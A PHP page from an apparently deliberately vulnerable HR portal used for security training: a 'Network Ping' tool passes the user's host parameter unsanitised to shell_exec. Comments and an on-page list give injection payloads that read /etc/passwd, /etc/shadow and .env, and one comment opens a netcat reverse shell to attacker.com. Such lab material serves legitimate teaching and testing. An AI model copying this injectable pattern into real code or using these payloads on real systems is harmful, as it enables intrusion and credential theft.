<?php
// ============================================================
// HR Portal - Network Ping Tool
// VULNERABILITIES:
//   #4  Command Injection - shell_exec("ping ... $host") unsanitised
// ============================================================

session_start();
if (!isset($_SESSION['user'])) { header('Location: /login.php'); exit; }
require_once __DIR__ . '/config.php';

set_time_limit(15); // ป้องกัน worker hang ระหว่าง scan

$host   = $_GET['host'] ?? '';
$output = '';

if ($host !== '') {
    // VULNERABLE: Command Injection - $host passed directly to shell
    // Payload: 127.0.0.1; id
    // Payload: 127.0.0.1; cat /etc/passwd
    // Payload: 127.0.0.1 && whoami
    // Payload: $(id)
    // Payload: `cat /etc/shadow`
    // Payload: | nc attacker.com 4444 -e /bin/sh

    // VULNERABLE: No CSRF token validation
    // timeout 10 ป้องกัน scanner hang — Command Injection ยังใช้งานได้ปกติ
    $cmd    = "timeout 10 ping -c 4 -W 2 " . $host; // VULNERABLE: Command Injection
    $output = shell_exec($cmd);                      // VULNERABLE: shell_exec with unsanitised input

    log_action($_SESSION['user'], "Ping executed: $cmd");
}

$page_title = 'Network Ping';
include __DIR__ . '/includes/header.php';
?>

<div class="page-header">
    <h4 class="mb-0 fw-bold"><i class="bi bi-wifi me-2" style="color:#1a5c2a;"></i>Network Diagnostic</h4>
    <small class="text-muted">Test network connectivity to hosts</small>
</div>

<div class="row g-4">
    <div class="col-md-5">
        <div class="card">
            <div class="card-header bg-white fw-semibold py-3">
                Ping Host
                <span class="badge bg-danger badge-vuln ms-2">Command Injection</span>
            </div>
            <div class="card-body">
                <!-- VULNERABLE: No CSRF token -->
                <form method="GET" action="/ping.php">
                    <div class="mb-3">
                        <label class="form-label">Hostname or IP Address</label>
                        <input type="text" name="host" class="form-control font-monospace"
                               placeholder="e.g. 8.8.8.8 or google.com"
                               value="<?= htmlspecialchars($host) ?>">
                        <div class="form-text text-danger">
                            <i class="bi bi-bug me-1"></i>
                            Try: <code>127.0.0.1; id</code> or <code>127.0.0.1 && cat /etc/passwd</code>
                        </div>
                    </div>
                    <button type="submit" class="btn text-white" style="background:#1a5c2a;">
                        <i class="bi bi-broadcast me-1"></i> Ping
                    </button>
                </form>
            </div>
        </div>

        <!-- PoC payloads -->
        <div class="card mt-3">
            <div class="card-header bg-white fw-semibold py-3">
                PoC Payloads <span class="badge bg-danger badge-vuln">Command Injection</span>
            </div>
            <div class="list-group list-group-flush small">
                <?php
                $payloads = [
                    '127.0.0.1; id'                  => 'Run id command',
                    '127.0.0.1; whoami'              => 'Get current user',
                    '127.0.0.1; cat /etc/passwd'     => 'Read /etc/passwd',
                    '127.0.0.1; ls /var/www/html'    => 'List web root',
                    '127.0.0.1 && env'               => 'Dump environment',
                    '127.0.0.1; cat /var/www/html/.env' => 'Read .env file',
                ];
                foreach ($payloads as $p => $label):
                ?>
                <a href="/ping.php?host=<?= urlencode($p) ?>"
                   class="list-group-item list-group-item-action d-flex justify-content-between">
                    <code><?= htmlspecialchars($p) ?></code>
                    <span class="text-muted"><?= $label ?></span>
                </a>
                <?php endforeach; ?>
            </div>
        </div>
    </div>

    <div class="col-md-7">
        <?php if ($output !== ''): ?>
        <div class="card">
            <div class="card-header bg-white fw-semibold py-3">
                <i class="bi bi-terminal me-2"></i>Output
                <code class="ms-2 small text-danger"><?= htmlspecialchars("ping -c 4 " . $host) ?></code>
            </div>
            <div class="card-body p-0">
                <pre class="p-3 mb-0 small" style="background:#1e1e1e;color:#4ec9b0;min-height:200px;"><?= htmlspecialchars($output ?: '(no output)') ?></pre>
            </div>
        </div>
        <?php elseif ($host !== ''): ?>
        <div class="alert alert-warning">No output returned from command.</div>
        <?php else: ?>
        <div class="card h-100 border-dashed">
            <div class="card-body d-flex align-items-center justify-content-center text-muted">
                <div class="text-center">
                    <i class="bi bi-broadcast fs-1 mb-2 d-block"></i>
                    Enter a host to ping
                </div>
            </div>
        </div>
        <?php endif; ?>
    </div>
</div>

<?php include __DIR__ . '/includes/footer.php'; ?>
